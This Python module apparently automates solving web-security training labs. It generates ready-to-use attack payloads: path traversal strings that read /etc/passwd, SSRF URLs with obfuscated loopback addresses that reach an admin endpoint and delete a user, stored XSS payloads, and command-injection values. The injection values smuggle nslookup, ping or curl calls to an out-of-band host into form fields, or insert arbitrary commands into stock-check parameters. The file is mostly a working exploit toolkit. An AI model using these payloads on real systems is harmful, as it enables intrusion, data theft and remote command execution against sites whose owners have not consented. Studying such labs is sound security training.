from __future__ import annotations

import re
from urllib.parse import urlparse


def build_path_traversal_candidates(baseline_filename: str) -> list[str]:
    prefix = ""
    extension = ""
    if "/" in baseline_filename:
        prefix = baseline_filename.rsplit("/", 1)[0] + "/"
    if "." in baseline_filename:
        extension = "." + baseline_filename.rsplit(".", 1)[1]

    raw_candidates = [
        "/etc/passwd",
        "../../../etc/passwd",
        "../../../../etc/passwd",
        "..%2f..%2f..%2fetc/passwd",
        "..%252f..%252f..%252fetc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",
        "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd",
    ]

    if extension:
        raw_candidates.extend(
            [
                f"../../../etc/passwd%00{extension}",
                f"../../../../etc/passwd%00{extension}",
            ]
        )

    prefixed = []
    if prefix:
        prefixed.extend(
            [
                prefix + "../../../etc/passwd",
                prefix + "../../../../etc/passwd",
                prefix + "..%2f..%2f..%2fetc/passwd",
                prefix + "..%252f..%252f..%252fetc/passwd",
            ]
        )

    deduped: list[str] = []
    for candidate in [*prefixed, *raw_candidates]:
        if candidate not in deduped:
            deduped.append(candidate)
    return deduped


def build_ssrf_stock_targets(exploit_server_url: str | None, next_product_path: str | None) -> list[tuple[str, str]]:
    loopback_bases = [
        "http://localhost",
        "http://127.0.0.1",
        "http://127.1",
        "http://0177.0000.0000.0001",
        "http://0x7F.0x00.0x00.0x01",
        "http://2130706433",
        "http://[::ffff:127.0.0.1]",
    ]

    targets: list[tuple[str, str]] = []
    if exploit_server_url:
        targets.append(("exploit-server", exploit_server_url.rstrip("/")))

    for base in loopback_bases:
        targets.extend(
            [
                ("admin", f"{base}/admin"),
                ("delete", f"{base}/admin/delete?username=carlos"),
            ]
        )

    targets.extend(
        [
            ("whitelist-admin", "http://username@stock.weliketoshop.net/"),
            ("whitelist-delete", "http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos"),
            ("blacklist-delete", "http://127.1/%2561dmin/delete?username=carlos"),
        ]
    )

    redirect_path = next_product_path or "/product/nextProduct"
    targets.extend(
        [
            ("open-redirect-admin", f"{redirect_path}?path=http://192.168.0.12:8080/admin"),
            ("open-redirect-delete", f"{redirect_path}?path=http://192.168.0.12:8080/admin/delete?username=carlos"),
        ]
    )

    deduped: list[tuple[str, str]] = []
    seen: set[str] = set()
    for label, payload in targets:
        if payload in seen:
            continue
        seen.add(payload)
        deduped.append((label, payload))
    return deduped


def build_comment_xss_strategies() -> list[dict[str, str]]:
    return [
        {
            "name": "stored-dom-angle-bracket-bypass",
            "comment": "<><img src=1 onerror=alert(1)>",
            "expected": "<img src=1 onerror=alert(1)>",
        },
        {
            "name": "stored-img-onerror",
            "comment": "<img src=1 onerror=alert(1)>",
            "expected": "<img src=1 onerror=alert(1)>",
        },
        {
            "name": "href-javascript",
            "comment": "pwnbscp-href-probe",
            "website": "javascript:alert(1)",
            "expected": "javascript:alert(1)",
        },
    ]


def normalize_oast_host(raw_target: str) -> str:
    target = raw_target.strip()
    if not target:
        raise ValueError("Empty OAST target.")

    parsed = urlparse(target if "://" in target else f"//{target}")
    host = (parsed.hostname or "").strip().strip(".")
    if not host:
        host = target.split("/", 1)[0].strip().strip(".")
    if not host:
        raise ValueError("Unable to extract OAST host.")

    if not re.fullmatch(r"[A-Za-z0-9.-]+", host):
        raise ValueError("OAST host contains unsupported characters.")

    return host


def build_feedback_oast_strategies(oast_domain: str) -> list[dict[str, str]]:
    host = normalize_oast_host(oast_domain)
    return [
        {
            "name": "email-pipe-pipe-nslookup",
            "field": "email",
            "value": f"pwn||nslookup {host}||@a.com",
        },
        {
            "name": "email-semicolon-nslookup",
            "field": "email",
            "value": f"pwn;nslookup {host};@a.com",
        },
        {
            "name": "email-amp-nslookup",
            "field": "email",
            "value": f"pwn&nslookup {host}&@a.com",
        },
        {
            "name": "subject-pipe-pipe-nslookup",
            "field": "subject",
            "value": f"pwn||nslookup {host}||",
        },
        {
            "name": "message-pipe-pipe-nslookup",
            "field": "message",
            "value": f"pwn||nslookup {host}||",
        },
        {
            "name": "email-dollar-paren-nslookup",
            "field": "email",
            "value": f"pwn$(nslookup {host})@a.com",
        },
        {
            "name": "subject-semicolon-ping",
            "field": "subject",
            "value": f"pwn;ping -c 1 {host};",
        },
        {
            "name": "subject-semicolon-curl",
            "field": "subject",
            "value": f"pwn;curl http://{host}/;",
        },
    ]


def build_stock_cmdi_strategies(stock_check_data: dict[str, str], command: str) -> list[dict[str, str]]:
    preferred_fields = ["storeId", "productId", "store", "product", "location"]
    candidate_fields: list[str] = []

    for field in preferred_fields:
        if field in stock_check_data and field not in candidate_fields:
            candidate_fields.append(field)

    for field in sorted(stock_check_data):
        lowered = field.lower()
        if field in candidate_fields:
            continue
        if any(token in lowered for token in ["csrf", "stockapi", "stock_api", "url", "endpoint", "submit"]):
            continue
        candidate_fields.append(field)

    if not candidate_fields:
        candidate_fields.append("storeId")

    templates = [
        ("pipe", "{base}|{cmd}"),
        ("semicolon", "{base};{cmd};"),
        ("amp-amp", "{base}&&{cmd}"),
        ("newline", "{base}\n{cmd}"),
    ]

    strategies: list[dict[str, str]] = []
    seen_values: set[tuple[str, str]] = set()
    for field in candidate_fields:
        base = stock_check_data.get(field) or "1"
        for suffix, raw_template in templates:
            payload_template = raw_template.format(base=base, cmd="{cmd}")
            value = payload_template.format(cmd=command)
            signature = (field, value)
            if signature in seen_values:
                continue
            seen_values.add(signature)
            strategies.append(
                {
                    "name": f"{field}-{suffix}",
                    "field": field,
                    "value": value,
                    "template": payload_template,
                }
            )
    return strategies
